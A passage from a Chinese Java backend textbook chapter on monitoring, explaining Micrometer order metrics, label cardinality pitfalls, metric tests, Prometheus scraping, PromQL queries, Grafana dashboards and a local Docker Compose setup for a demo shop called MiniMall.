 .description("下单耗时（含事务提交）") .tag("outcome", outcome)

 .serviceLevelObjectives(Duration.ofMillis(50), Duration.ofMillis(100), Duration.ofMillis(300), Duration.ofSeconds(1))

 .register(registry); }

 _/\*\* 下单开始：在途数加一，并开始计时 \*/_ public Timer.Sample start() {

 inflight.incrementAndGet(); return Timer.start(registry);

 }

 _/\*\* 事务提交成功之后调用 \*/_ public void success(Timer.Sample sample, BigDecimal totalAmount) {

 inflight.decrementAndGet(); sample.stop(successTimer);

 placed.increment(); amount.record(totalAmount.doubleValue()); _// 指标是近似统计，不是账本_

 }

 public void failure(Timer.Sample sample, ErrorCode reason) { inflight.decrementAndGet();

 sample.stop(failureTimer); failed.getOrDefault(reason, failed.get(ErrorCode.INTERNAL\_ERROR)).increment(); }

}

- **构造器中注入 MeterRegistry** ，Spring Boot 自动配置的就是 PrometheusMeterRegistry

### （ /actuator/beans 显示 orderMetrics 依赖 prometheusMeterRegistry ）。 Counter.builder(...).register(registry) 对同名同标签的指标是幂等的，重复调用返回同一个对象， 但每次都要查一次表，所以在构造器中创建好并保存为字段。

- **reason 标签只取 4 个固定值**，“库存不足的次数”就是 reason="INSUFFICIENT\_STOCK" 这一条序列。**预**

### 先注册让它们从启动起就以 0 出现：Prometheus 计算增量至少需要两个样本，一条“第一次出现时就是 1”的序列，第一次增长会被漏算，依赖它的告警也就不会触发。

- **Timer 用 SLO 桶**： serviceLevelObjectives 指定 50 毫秒、100 毫秒、300 毫秒、1 秒四个边界， Prometheus 中就有这四个 le （less than or equal）桶，可以直接回答“多少比例的下单在 300 毫秒 内完成”，也能估算分位数（54.6.4 节）。
- **Timer.Sample**： Timer.start() 记下开始时刻， sample.stop(timer) 时才决定记到哪个 Timer 上—— 成功和失败分开统计，因为失败的请求往往很快，混在一起会拉低平均耗时，掩盖真实的变慢。
- **Gauge 的对象由字段持有**，原因见本节末尾的常见错误。

### OrderService 中这样使用（第 39 章的 TransactionTemplate ）：

**src/main/java/com/example/minimall/service/OrderService.java（节选）** **Java**

public OrderResponse createOrder(Long userId, CreateOrderRequest request) { Timer.Sample sample = orderMetrics.start();

 try { _// execute 返回时事务已经提交，提交成功才记为“下单成功”_

 OrderResponse order = transactionTemplate.execute( status -\> doCreateOrder(userId, request));

 orderMetrics.success(sample, order.totalAmount()); return order;

 } catch (BusinessException e) {

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

 orderMetrics.failure(sample, e.getErrorCode()); throw e;

 } catch (RuntimeException e) { orderMetrics.failure(sample, ErrorCode.INTERNAL\_ERROR);

 throw e; }

}

### 开发者思维 为什么要等事务提交以后才计数？

### 如果在 @Transactional 方法内部 placed.increment() ，计数发生在提交之前：提交失败（死锁、连接

### 断开）时，订单回滚了，指标却已经多了一单。用 TransactionTemplate 把事务限定在 execute 内 部， execute 正常返回才说明已经提交，指标与数据库的事实一致；计时也因此包含了提交本身的耗 时。

### 另一方面，指标不是账本：应用重启后计数器从 0 开始，抓取间隔内的数据可能丢失， double 也有精 度误差。“今天成交了多少钱”这种对账数字必须来自数据库，指标只用来观察趋势和发现异常。

## 54.5.5 查看指标：metrics 与 prometheus 两个端点

### /actuator/metrics 返回 JSON，适合人临时查看。作者的工程中它列出了 109 个名称，按前缀可归为：

application.\* 、 disk.\* 、 executor.\* 、 hikaricp.connections.\* 、 http.server.requests 、 jdbc.connections.\* 、 jvm.\* 、 logback.events 、 minimall.orders.\* 、 minimall.products.\* （54.5.6 节的 @Timed ）、 process.\* 、 rabbitmq.\* 、 spring.security.\* 、 system.cpu.\* 、 tomcat.sessions.\* 。查看某 一个指标（真实输出，格式化后，省略了 application 标签；这次运行没有开启独立管理端口，所以 uri 中 出现了 /actuator/... ，而独立管理端口上的请求不计入这个指标，见 54.3.5 节）：

**JSON**

GET /actuator/metrics/http.server.requests {

 "name": "http.server.requests", "baseUnit": "seconds", "measurements": \[ {"statistic": "COUNT", "value": 28},

 {"statistic": "TOTAL\_TIME", "value": 2.7767488}, {"statistic": "MAX", "value": 0.9343046} \],

 "availableTags": \[ {"tag": "exception", "values": \["none"\]}, {"tag": "method", "values": \["POST", "GET"\]}, {"tag": "error", "values": \["none"\]},

 {"tag": "uri", "values": \["/actuator/health", "/api/orders", "/actuator/health/\*\*", "/actuator/metrics", "/api/products/{id}", "/\*\*"\]},

 {"tag": "outcome", "values": \["CLIENT\_ERROR", "SERVER\_ERROR", "SUCCESS"\]}, {"tag": "status", "values": \["200", "201", "400", "401", "503", "404", "409"\]} \] }

### 加上 ?tag=uri:/api/products/%7Bid%7D （花括号要做 URL 编码）可以只看一个接口： COUNT=11,

### TOTAL\_TIME=0.973775, MAX=0.8522587 ， status 只剩 404 和 200 。

/actuator/prometheus 是给 Prometheus 抓取的，响应头为 Content-Type: text/plain;version=0.0.4;charset=utf-8 。一组下单请求（6 次成功、2 次库存不足、1 次商品下架）之 后，自定义指标的输出如下（真实输出，节选：省略了每行都有的 application="minimall" 标签、 # HELP 与 # TYPE 注释行、 outcome="failure" 的计时序列，以及金额直方图的另外 3 个桶和 \_count ）：

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

minimall\_orders\_placed\_total 6.0 minimall\_orders\_failed\_total{reason="INSUFFICIENT\_STOCK"} 2.0

minimall\_orders\_failed\_total{reason="INTERNAL\_ERROR"} 0.0 minimall\_orders\_failed\_total{reason="PRODUCT\_NOT\_FOUND"} 0.0

minimall\_orders\_failed\_total{reason="PRODUCT\_OFF\_SALE"} 1.0 minimall\_orders\_create\_duration\_seconds\_bucket{outcome="success",le="0.05"} 5

minimall\_orders\_create\_duration\_seconds\_bucket{outcome="success",le="0.1"} 6 minimall\_orders\_create\_duration\_seconds\_bucket{outcome="success",le="0.3"} 6

minimall\_orders\_create\_duration\_seconds\_bucket{outcome="success",le="1.0"} 6 minimall\_orders\_create\_duration\_seconds\_bucket{outcome="success",le="+Inf"} 6

minimall\_orders\_create\_duration\_seconds\_count{outcome="success"} 6 minimall\_orders\_create\_duration\_seconds\_sum{outcome="success"} 0.1807755

minimall\_orders\_create\_duration\_seconds\_max{outcome="success"} 0.0599356 minimall\_orders\_amount\_yuan\_bucket{le="500.0"} 0

minimall\_orders\_amount\_yuan\_bucket{le="1000.0"} 6 minimall\_orders\_amount\_yuan\_sum 4302.0

minimall\_orders\_amount\_yuan\_max 717.0 minimall\_orders\_inflight 0.0

### 读法：Counter 加上了 \_total 后缀；Timer 变成以秒为单位的 \_seconds 直方图， le 桶是累计的

### （ le="0.1" 的 6 包含了 le="0.05" 的 5），再加上 \_count 、 \_sum 和单独的 \_max ； DistributionSummary 的基本单位 yuan 进入了名字。6 单的平均耗时是 0.1807755 / 6 ≈ 30 毫秒，其中 5 单在 50 毫秒以内，最慢的一单约 60 毫秒。

### 常见错误 把计数器命名为 xxx.created

### 错误写法： Counter.builder("minimall.orders.created") ，然后在 Prometheus 中查 minimall\_orders\_created\_total ，什么也查不到。

### 后果：作者用 PrometheusMeterRegistry 直接验证，几个名字的真实转换结果是：

minimall.orders.created（Counter） -\> minimall\_orders\_total minimall.login.info（Counter） -\> minimall\_login\_total

minimall.users.created（Gauge） -\> minimall\_users minimall.orders.placed（Counter） -\> minimall\_orders\_placed\_total

### \_created 、 \_info 、 \_total 、 \_bucket 等是 OpenMetrics 规范的保留后缀（例如 xxx\_created 用于

### 表示计数器的创建时间），Micrometer 1.13 起使用的 Prometheus 客户端 1.x 会把它们从名字末尾去 掉。

### 正确写法：避开这些保留词，例如用 placed （下单）代替 created ；写完指标后，一定到

### /actuator/prometheus 中确认实际名字，再写看板和告警。

## 54.5.6 @Timed：用注解计时

### 对“只需要计时、不需要区分成功失败”的方法，可以用注解：

**src/main/java/com/example/minimall/service/ProductService.java（节选）** **Java**

@Timed(value = "minimall.products.query", description = "按 id 查询商品的耗时") public ProductResponse getProduct(Long id) { ... }

### 它依赖 AOP（ spring-boot-starter-aop ），并且需要 management.observations.annotations.enabled: true ，这个开关默认是 false 。作者在关闭时查看 /actuator/metrics ，109 个名字中没有 minimall.products.query ；打开后输出（真实输出，省略 application 标签）：

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性 `minimall_products_query_seconds_count{class="com.example.minimall.service.ProductService",`
`     exception="none",method="getProduct"} 21 `

```
minimall_products_query_seconds_count{class="com.example.minimall.service.ProductService",    exception="BusinessException",method="getProduct"} 1
```

切面自动加上了 `class` 、 `method` 、 `exception` 三个标签。它和第 29 章的切面一样有“自调用不生效”的限 制：同一个类中 `this.getProduct()` 不经过代理，不会被计时。

**常见错误** **Gauge 测量的对象被垃圾回收了** **错误写法**： `registry.gauge("demo.inflight", new AtomicInteger(3));` ，传进去的对象没有任何其他引 用。

**后果**：Micrometer 对 Gauge 测量的对象只持有**弱引用**，以免监控本身造成内存泄漏。作者用一个小程 序验证（真实输出）：

` GC  `前：`inflight=3.0`，`queue.size=2.0` ` GC  `后：`inflight=NaN`，`queue.size=2.0`

垃圾回收之后，没有被引用的 `AtomicInteger` 消失了，Gauge 只能返回 `NaN` ；由字段持有的 `queue` 不 受影响。

**正确写法**：被测量的对象必须由一个长期存在的对象（例如 Spring Bean 的字段）强引用，就像 `OrderMetrics` 中的 `inflight` 。另外，Gauge 的取值函数在每次抓取时执行，不要在里面查数据库； “低库存商品数”这类数据应由定时任务定期刷新到一个 `AtomicLong` ，Gauge 只读这个值。

### 54.5.7 标签与基数爆炸 SHOULD KNOW

一个指标有多少条时间序列，等于它每个标签不同取值个数的**乘积**，这个数叫 **基数（Cardinality）**。 `http.server.requests` 有 `method` 、 `uri` 、 `status` 、 `outcome` 、 `exception` 、 `error` 六个标签，每多一个接 口、一种状态码，序列就会成倍增加；开启直方图（54.7.2 节）后，每条序列还要再乘上桶的个数。作者的 工程开启直方图后，每条 `http.server.requests` 序列有 69 个桶，区区 8 条序列就产生了 552 行桶数据。 Prometheus 要为每条时间序列在内存中维护索引和最近的数据块，**序列数是它最主要的成本**。标签只能取**有** **限、可枚举**的值：HTTP 方法、状态码、接口模板、错误码、订单状态都可以；用户 id、订单号、手机号、完 整 URL、异常消息都不可以。

Spring MVC 已经替你守住了服务端这一关： `uri` 标签取的是路由模板 `/api/products/{id}` ，而不是 `/api/products/15` ；没有匹配到任何接口的请求统一记为 `/**` （54.5.5 节的输出中就有）。否则，扫描器随 便请求一万个不存在的地址，就能制造一万条序列。

**调试训练** **把 userId 当作标签，监控系统被拖垮** **现象（Symptom）**：上线一个“按用户统计下单次数”的需求后， `/actuator/prometheus` 的响应越来 越大，Prometheus 内存持续上涨，看板查询变慢。

**错误信息（Error Message）**：没有任何报错。抓取结果中出现了大量结构相同、只有 `userId` 不同的 行（真实输出，节选）：

```
minimall_orders_by_user_total{application="minimall",userId="1"} 1.0minimall_orders_by_user_total{application="minimall",userId="10"} 1.0
minimall_orders_by_user_total{application="minimall",userId="100"} 1.0
```

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

**可能原因（Possible Causes）**：1. 某个指标的标签使用了无界取值（用户 id、订单号、URL）；2. HTTP 客户端用字符串拼接 URL；3. 新增了大量接口或实例。

**排查过程（Investigation）**：1. 统计每个指标名的行数，行数最多的就是嫌疑人。作者用 200 个不同 用户各下一单后执行（真实输出，前三行）：

**Shell**

curl -s http://localhost:8081/actuator/prometheus \| grep -v '^#' \\ \| sed -E 's/\[{ \].\*//' \| sort \| uniq -c \| sort -rn \| head

 207 http\_server\_requests\_seconds\_bucket 200 minimall\_orders\_by\_user\_total

 58 http\_server\_requests\_active\_seconds\_bucket

一个用户一条序列，整个抓取结果也从 56,521 字节增长到 102,557 字节（其中也包括下单接口自身新 增的序列）。2. 读代码，找到注册它的地方：

**Java**

Counter.builder("minimall.orders.by.user") .tag("userId", String.valueOf(userId)) _// 每个用户一条序列_

 .register(registry) .increment();

3. 顺带检查 HTTP 客户端。作者用 Spring Boot 自动配置的 RestClient.Builder 调用支付服务，分 别用字符串拼接 uri("/pay/orders/" + i) 和 URI 模板 uri("/pay/orders/{id}", i) 各请求 150 次。拼接版本在第 100 个不同的 uri 值之后，日志出现：

WARN ... s.b.a.a.m.OnlyOnceLoggingDenyMeterFilter : Reached the maximum number of 'uri' tags for 'http.client.requests'. Are you using 'uriVariables'?

这是 Spring Boot 的保护（ management.metrics.web.client.max-uri-tags ，默认 100）：超出的新值 直接丢弃。代价是，**之后连正确的 /pay/orders/{id} 序列也被丢弃了**，作者在抓取结果中找不到它； 单独运行模板版本时，则只有一条 uri="/pay/orders/{id}" 的序列，计数为 150。 **根本原因（Root Cause）**：用户 id 是无界取值，不能作为标签。“某个用户下了几单”是明细数据， 属于数据库、日志或链路追踪。

**修复（Fix）**：删除这个指标，需要按用户分析时查数据库或日志；HTTP 客户端一律使用 URI 模板。作 为最后一道防线，可以限制某个标签的取值个数：

**Java**

@Bean MeterFilter capUserIdTag() {

 _// userId 标签最多 20 个不同取值，超出的直接丢弃_ return MeterFilter.maximumAllowableTags("minimall.orders.by.user", "userId", 20, MeterFilter.deny());

}

作者加上它之后，60 个用户下单只产生了 20 条序列， minimall\_orders\_placed\_total 仍是准确的 60。

**预防（Prevention）**：代码评审时，对每个 .tag(...) 都问一句“它最多有多少种取值”；把指标名 和标签集中在 OrderMetrics 这样的类里，便于审查。

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

## 54.5.8 测试业务指标

### 指标也是代码，同样要测试。 SimpleMeterRegistry 是一个内存中的注册表，不需要启动 Spring：

**src/test/java/com/example/minimall/service/OrderServiceMetricsTest.java（节选）** **Java**

private final SimpleMeterRegistry registry = new SimpleMeterRegistry();

@BeforeEach void setUp() {

 TransactionTemplate tx = new TransactionTemplate(mock(PlatformTransactionManager.class)); orderService = new OrderService(productMapper, mock(OrderMapper.class),

 mock(OrderItemMapper.class), tx, new OrderMetrics(registry)); when(productMapper.findById(15L)).thenReturn(Optional.of(product(15L, "459.00"))); }

@Test void should\_count\_failure\_by\_reason\_when\_stock\_insufficient() {

 when(productMapper.decreaseStock(anyLong(), anyInt())).thenReturn(0);

 assertThatThrownBy(() -\> orderService.createOrder(1L, request(15L, 1))) .isInstanceOf(BusinessException.class);

 assertThat(registry.get("minimall.orders.failed") .tag("reason", "INSUFFICIENT\_STOCK").counter().count()).isEqualTo(1.0);

 assertThat(registry.get("minimall.orders.placed").counter().count()).isZero(); assertThat(registry.get("minimall.orders.create.duration")

 .tag("outcome", "failure").timer().count()).isEqualTo(1); }

### TransactionTemplate 配一个 Mockito 模拟的事务管理器，回调照常执行，不需要数据库（第 49 章）。另

### 一个测试验证成功路径：计数为 1、金额汇总为 918（2 × 459）、在途数回到 0。运行结果（真实输出，原 文是一行）：

\[INFO\] Tests run: 2, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 2.640 s -- in com.example.minimall.service.OrderServiceMetricsTest

\[INFO\] BUILD SUCCESS

### 最佳实践 指标的命名与设计

1. 名字用小写、点分隔，形如“应用.领域.对象.动作”： minimall.orders.placed 。不要把单位写进名 字，用 baseUnit 或 Timer 自带的秒；避开 created 、 info 、 total 、 bucket 等保留后缀。
2. 标签只用有限、可枚举的值，每个标签几十个取值以内；明细（用户、订单）交给日志和链路。
3. 预先注册已知的标签组合，让它们从 0 开始出现。
4. 成功与失败分开计时；延迟用直方图或 SLO 桶，而不是只看平均值。
5. 名字、标签、桶边界集中定义在一个类里，并用 SimpleMeterRegistry 写单元测试。
6. 上线前到 /actuator/prometheus 核对实际输出的名字与行数。

### 深入原理 为什么推荐直方图，而不是在应用里算好 P99 ADVANCED

### Timer 还可以用 publishPercentiles(0.95, 0.99) 让应用自己算出分位数，直接输出 quantile="0.99" 这样的序列。问题是：分位数不能聚合。三个实例的 P99 分别是 100、200、900 毫秒，整体的 P99 既 不是平均值 400，也不是最大值 900，必须拿到原始分布才能算。直方图输出的是“每个桶里有多少

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

次”的计数，计数可以跨实例相加，所以 Prometheus 能先 `sum` 再用 `histogram_quantile` 算出整体分 位数（54.6.4 节）。代价是序列更多，这也是要控制桶数量的原因。

另外， `_max` 不是“有史以来的最大值”，而是最近一段时间窗口（默认约 2 分钟）内的最大值，会随 时间滚动衰减，适合观察近期的毛刺。

### 54.6 Prometheus 与 Grafana SHOULD KNOW

### 54.6.1 拉取模型

**Prometheus** 是一个开源的监控系统和时间序列数据库，云原生领域的事实标准。它采用 **拉取模型（Pull** **Model）**：按固定间隔（通常 15 秒）主动请求每个 **抓取目标（Target）** 的指标地址，这个动作叫 **抓取** **（Scrape）**，把得到的样本存进本地的时间序列数据库。

MiniMall 实例 1

抓取

/actuator/prometheus

| Grafana |  | Prometheus |  | MiniMall 实例 2 |
| --- | --- | --- | --- | --- |
|  | 查询 | 每 15 秒抓取 | 抓取 |  |
| 用 PromQL 查询并画图 |  | 存储与计算规则 |  | /actuator/prometheus |

存储与计算规则

|  | Alertmanager | 值班人员 |
| --- | --- | --- |
| 告警 | 告警 | 告警 |
|  | 分组、去重、路由 | 企业微信、钉钉、邮件 |

拉取模型有几个好处：应用不需要知道监控系统的地址，只要暴露一个 HTTP 端点；抓取失败本身就是信 号，Prometheus 为每个目标自动生成指标 `up` ，抓不到时为 0，“实例宕机”的告警就靠它；监控系统决定 抓取频率，应用不会把监控系统压垮。代价是 Prometheus 必须能通过网络访问到每个实例（所以管理端口 要对内网开放）；运行几秒就结束的批处理任务来不及被抓取，需要先把指标推给 Pushgateway 中转。

### 54.6.2 抓取配置

| `monitoring/prometheus/prometheus.yml` | **（示例，节选）** | **YAML** |
| --- | ---: | --- |
| `global:` |  |  |
| `scrape_interval:` `15s` _# 每_ | `  15  ` | _秒抓取一次_ |
| `evaluation_interval:` `15s` _# 每_ | `  15  ` | _秒计算一次告警规则_ |

```
rule_files:
  - /etc/prometheus/alert-rules.yml
alerting:
  alertmanagers:
    - static_configs:        - targets:
            - alertmanager:9093scrape_configs:
  - job_name: minimall
    metrics_path: /actuator/prometheus
```

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

 scrape\_timeout: 10s static\_configs:

 - targets: - host.docker.internal:8081 _# 管理端口；多实例时逐个列出_

 labels: env: dev

 _# 如果 /actuator/prometheus 要求认证，改用下面的写法（密码放在文件里，不写进配置）_ _# basic\_auth:_

 _# username: prometheus_ _# password\_file: /etc/prometheus/secrets/actuator-password_

- job\_name 会成为每条序列的 job 标签， targets 中的地址成为 instance 标签，所以 PromQL 可以按 实例分组。
- Spring Boot 的默认路径不是 Prometheus 习惯的 /metrics ，必须写 metrics\_path 。
- 实例很多、经常变化时，用服务发现代替 static\_configs ，例如 Kubernetes 的 kubernetes\_sd\_configs ，或第 58 章注册中心对应的服务发现配置。

## 54.6.3 Counter 只增不减，为什么还要 rate

### 计数器的原始值本身意义不大： minimall\_orders\_placed\_total = 182345 只说明“从进程启动到现在”下了 这么多单，而且应用一重启就归零。我们关心的是变化速度：

- rate(x\[5m\]) ：过去 5 分钟内平均**每秒**增加多少，能自动识别并处理计数器因重启而归零的情况。
- increase(x\[1h\]) ：过去 1 小时增加了多少，约等于 rate(x\[1h\]) \* 3600 。
- 时间窗口至少取抓取间隔的 4 倍（15 秒抓一次就至少 1 分钟）。 rate 至少需要窗口内的两个样本，窗

### 口太短时，一次抓取失败或时间没对齐就只剩一个样本，结果时有时无；4 倍是留出的余量。Grafana 提 供的变量 $\_\_rate\_interval 会自动算出合适的窗口。

## 54.6.4 常用 PromQL

### PromQL 是 Prometheus 的查询语言。下面这些查询覆盖了日常的大部分需要（示例，指标名与标签来自本

### 章工程的真实输出）：

\# 1. 业务接口每秒请求数（QPS），按接口分组 sum by (uri) (

 rate(http\_server\_requests\_seconds\_count{application="minimall", uri=~"/api/.\*"}\[5m\]))

\# 2. 5xx 错误率：5xx 请求速率 / 全部请求速率 sum(rate(http\_server\_requests\_seconds\_count{uri=~"/api/.\*", status=~"5.."}\[5m\])) / sum(rate(http\_server\_requests\_seconds\_count{uri=~"/api/.\*"}\[5m\]))

\# 3. 接口 P99 延迟（需要开启直方图） histogram\_quantile(0.99,

 sum by (le) (rate(http\_server\_requests\_seconds\_bucket{uri=~"/api/.\*"}\[5m\])))

\# 4. 每分钟成功下单数；按原因统计的下单失败 sum(rate(minimall\_orders\_placed\_total\[5m\])) \* 60

sum by (reason) (rate(minimall\_orders\_failed\_total\[5m\])) \* 60

\# 5. 300 毫秒内完成的下单占比（直接利用 SLO 桶） sum(rate(minimall\_orders\_create\_duration\_seconds\_bucket{outcome="success", le="0.3"}\[5m\])) / sum(rate(minimall\_orders\_create\_duration\_seconds\_count{outcome="success"}\[5m\]))

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性 ` # 6.  `每个实例的连接池使用率

```
max by (instance) (hikaricp_connections_active / hikaricp_connections_max)
```

`{uri=~"/api/.*"}` 是正则匹配，用来排除 `/readyz` 这类探针请求； `sum by (le)` 把所有实例、所有接口的 桶相加，只保留 `le` 标签，然后才能求分位数。

**常见错误** **先 sum 再 rate** **错误写法**： `rate(sum(http_server_requests_seconds_count)[5m:])` ，先把所有实例的计数加起来，再求 速率。

**后果**：某个实例重启、计数器归零时，总和会突然下降， `rate` 把这次“下降”当成计数器重置，算出一 个巨大的虚假尖峰。另一个常见错误是对 Gauge（如 `hikaricp_connections_active` ）使用 `rate` ， Gauge 本来就是当前值，求速率没有意义。

**正确写法**：**先** `rate` **再** `sum` ，即 `sum(rate(x[5m]))` ：每条序列各自处理重置，再把速率相加。Gauge 直接用 `max` 、 `avg` 、 `sum` 聚合。

**深入原理** **histogram\_quantile 是怎样“算出”P99 的** 直方图只记录“落在每个桶里的次数”，并不知道每次请求的具体耗时，分位数是**估算**出来的。以作者 工程中 `GET /api/products/{id}` 的真实桶数据为例（共 21 次请求，节选）：

```
le="0.006990506"  1      le="0.008388607" 12     le="0.009786708" 16le="0.022369621" 18      le="0.027962026" 20     le="0.894784851" 20
le="0.984263336" 21      le="+Inf"        21
```

求 P50：目标排名 0.5 × 21 = 10.5，第一个累计计数达到 10.5 的桶是 `le="0.008388607"` （12），它 的下界是上一个桶的边界 0.006990506（累计 1）。Prometheus 假设桶内均匀分布、线性插值： 0.006990506 + (0.008388607 − 0.006990506) × (10.5 − 1) / (12 − 1) ≈ 0.0082 秒，即约 8.2 毫 秒。用同样的方法求 P99：排名 20.79，落在 `le="0.984263336"` 的桶中，结果约 0.97 秒。 两个启示：第一，估算误差最多是一个桶的宽度，桶边界要覆盖你关心的范围（例如 SLO 的 300 毫 秒）。第二，这 21 次请求的平均耗时只有 56 毫秒（ `_sum` 为 1.1768549 秒），可 P99 将近 1 秒—— 那是应用刚启动时第一次请求的预热耗时。平均值会把少数很慢的请求“平均掉”，而用户感受到的恰 恰是这些慢请求，所以告警看分位数。

### 54.6.5 Grafana 看板

**Grafana** 是一个开源的可视化平台：连接 Prometheus 等 **数据源（Data Source）**，把 PromQL 查询结果 画成 **面板（Panel）**，若干面板组成一个 **看板（Dashboard）**。在界面上手工搭建的看板很难评审和复用， 推荐用 **配置即代码（Provisioning）**：数据源和看板都以文件形式放进代码仓库，Grafana 启动时自动加 载。

`monitoring/grafana/provisioning/datasources/prometheus.yml` **YAML** `apiVersion:` `1`

```
datasources:
  - name: Prometheus
```

 `type:` `prometheus` `uid:` `prometheus` _# 看板_`  JSON  `_通过这个_`  uid  `_引用数据源_

```
    access: proxy
```

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

 url: http://prometheus:9090 isDefault: true

 editable: false

### 看板本身是一个 JSON 文件。下面是 MiniMall 看板中“接口延迟”面板的节选，完整的 11 个面板见配套源 码 monitoring/grafana/dashboards/minimall-overview.json ：

**JSON**

{ "type": "timeseries",

 "title": "接口延迟 P50 / P95 / P99", "datasource": { "type": "prometheus", "uid": "prometheus" },

 "gridPos": { "h": 8, "w": 12, "x": 12, "y": 4 }, "fieldConfig": { "defaults": { "unit": "s" } },

 "targets": \[ { "refId": "C", "legendFormat": "P99",

 "expr": "histogram\_quantile(0.99, sum by (le) (rate(...\[$\_\_rate\_interval\])))" } \]

}

### 为了排版， rate(...) 中省略了选择器 http\_server\_requests\_seconds\_bucket{application="minimall", instance=~"$instance", uri=~"/api/.\*"} ，配套文件中是完整的查询。

$instance 是看板顶部的下拉变量，取值来自 label\_values(up{job="minimall"}, instance) ，可以查看全 部或单个实例； unit 让纵轴显示成毫秒、秒等可读的单位。MiniMall 看板的布局是：第一行 5 个数字面板 （在线实例、业务 QPS、5xx 错误率、最近 1 小时下单数、GC 后老年代占用），下面依次是接口吞吐量与 延迟、下单成功与失败、下单耗时 P99、连接池、JVM 堆内存——从上到下，从“用户是否受影响”到“资 源是否吃紧”。

## 54.6.6 用 Docker Compose 快速体验

**monitoring/compose.yaml（示例，节选）** **YAML**

services: prometheus:

 image: prom/prometheus:v3.5.0 command:

 - --config.file=/etc/prometheus/prometheus.yml - --storage.tsdb.path=/prometheus

 - --storage.tsdb.retention.time=15d - --web.enable-lifecycle _# 允许 POST /-/reload 热加载配置_

 ports: - "127.0.0.1:9090:9090" _# 只发布到本机回环地址，只供本机浏览器访问_

 volumes: - ./prometheus/prometheus.yml:/etc/prometheus/prometheus.yml:ro

 - ./prometheus/alert-rules.yml:/etc/prometheus/alert-rules.yml:ro - prometheus-data:/prometheus

 extra\_hosts: - "host.docker.internal:host-gateway" _# Linux 上让容器访问宿主机_

 grafana: image: grafana/grafana:12.1.0

 ports: - "127.0.0.1:3000:3000" _# 只供本机浏览器访问_

 environment: GF\_SECURITY\_ADMIN\_USER: admin

 GF\_SECURITY\_ADMIN\_PASSWORD: ${GRAFANA\_ADMIN\_PASSWORD:-admin} _# 仅本地体验_

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性 `volumes:`

```
      - ./grafana/provisioning:/etc/grafana/provisioning:ro      - ./grafana/dashboards:/etc/grafana/dashboards:ro
      - grafana-data:/var/lib/grafana    depends_on:
      - prometheusvolumes:
  prometheus-data:  grafana-data:
```

在 `monitoring` 目录中执行 `docker compose up -d` ，打开 `http://localhost:9090/targets` ， `minimall` 目标 应为 UP；再打开 `http://localhost:3000` ，在 MiniMall 文件夹中找到看板。这些端口都只发布到 `127.0.0.1` （第 51 章 51.6 节）：Prometheus 开启了可以重载、关闭服务的管理接口，Grafana 在没有设 置 `GRAFANA_ADMIN_PASSWORD` 时使用默认密码 `admin` ，都不能让局域网中的其他电脑访问。完整文件还包含

54.10 节的 Alertmanager，它的 9093 端口同样只发布到本机。MiniMall 本身运行在宿主机上时，容器通 过 `host.docker.internal` 访问它（Docker Desktop 自带这个名字，Linux 上靠 `extra_hosts` 中的 `host-` `gateway` ）；如果 MiniMall 也在同一个 Compose 网络中（第 51 章），目标直接写服务名，例如 `minimall:8081` 。

**重要说明** **关于本节配置的验证** 作者的验证环境没有 Docker，本节的 Compose、Prometheus、Alertmanager 与 Grafana 配置按各 自的官方格式编写，用 YAML、JSON 解析器检查过语法，镜像标签 `prom/prometheus:v3.5.0` 、 `prom/alertmanager:v0.28.1` 、 `grafana/grafana:12.1.0` 已在 Docker Hub 上确认存在，但没有实际启 动容器；PromQL 查询均为示例。被抓取的 `/actuator/prometheus` 输出则全部来自真实运行。

**调试训练** **Prometheus 抓不到数据，/actuator/prometheus 是 404** **现象（Symptom）**：配置里明明写了 `include: health,info,metrics,prometheus,loggers` ， Prometheus 的 Targets 页面中 `minimall` 却是 DOWN，手工访问也是 404。

**错误信息（Error Message）**（真实输出）：

```
o.s.b.a.e.web.EndpointLinksResolver      : Exposing 4 endpoints beneath base path '/actuator'GET /actuator/prometheus -> 404 {"status":404,"code":"RESOURCE_NOT_FOUND",...}
```

`GET /actuator/metrics/minimall.orders.placed -> 200`（指标本身一切正常）

**可能原因（Possible Causes）**：1. 缺少 `micrometer-registry-prometheus` 依赖；2. 端点没有暴露或拼 写错误；3. Prometheus 访问的端口或路径不对（管理端口、 `metrics_path` ）；4. 端点要求认证而 Prometheus 没有配置 `basic_auth` （此时是 401）。

**排查过程（Investigation）**：1. 配置了 5 个端点，日志却只暴露了 4 个，说明有一个端点“不存 在”。2. 访问 `/actuator` 链接列表，里面没有 `prometheus` 。3. `mvn dependency:tree | grep` `prometheus` 没有输出。

**根本原因（Root Cause）**： `prometheus` 端点只有在类路径上存在 Prometheus 注册表时才会创建。缺 少依赖时，Spring Boot 退回到内存中的 `SimpleMeterRegistry` ， `/actuator/metrics` 照常工作，所以 很容易误以为“指标没问题”。

**修复（Fix）**：

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

**XML**

```
<dependency>
  <groupId>io.micrometer</groupId>
  <artifactId>micrometer-registry-prometheus</artifactId>  <scope>runtime</scope>
</dependency>
```

**预防（Prevention）**：部署检查清单中加入“ `/actuator/prometheus` 返回 200 且包含 `minimall_` 开头

的指标”；为 `up == 0` 配置告警（54.10 节），抓取失败第一时间就会知道。

### 54.7 关键指标：上线后该盯着什么 MUST KNOW

Actuator 默认就提供了一百多个指标，全都画出来只会让人眼花。先抓住最重要的几类。

### 54.7.1 黄金信号

Google 在《SRE》一书中提出，面向用户的服务首先要监控四个 **黄金信号（Golden Signals）**：

| **信号** | **含义** | **MiniMall 中的指标** |
| --- | --- | --- |
| 延迟 Latency | 处理一个请求要多久，成功与失败分开看 | `http_server_requests_seconds_bucket` 的 P95/P99；`minimall_orders_create_duration_seconds` |
| 流量 Traffic | 系统承受了多少需求 | 业务接口 QPS；每分钟下单数 |
| 错误 Errors | 失败请求的比例 | 5xx 占比； `minimall_orders_failed_total` |
| 饱和度Saturation | 资源还剩多少余量 | 连接池等待数、线程数、堆内存、CPU |

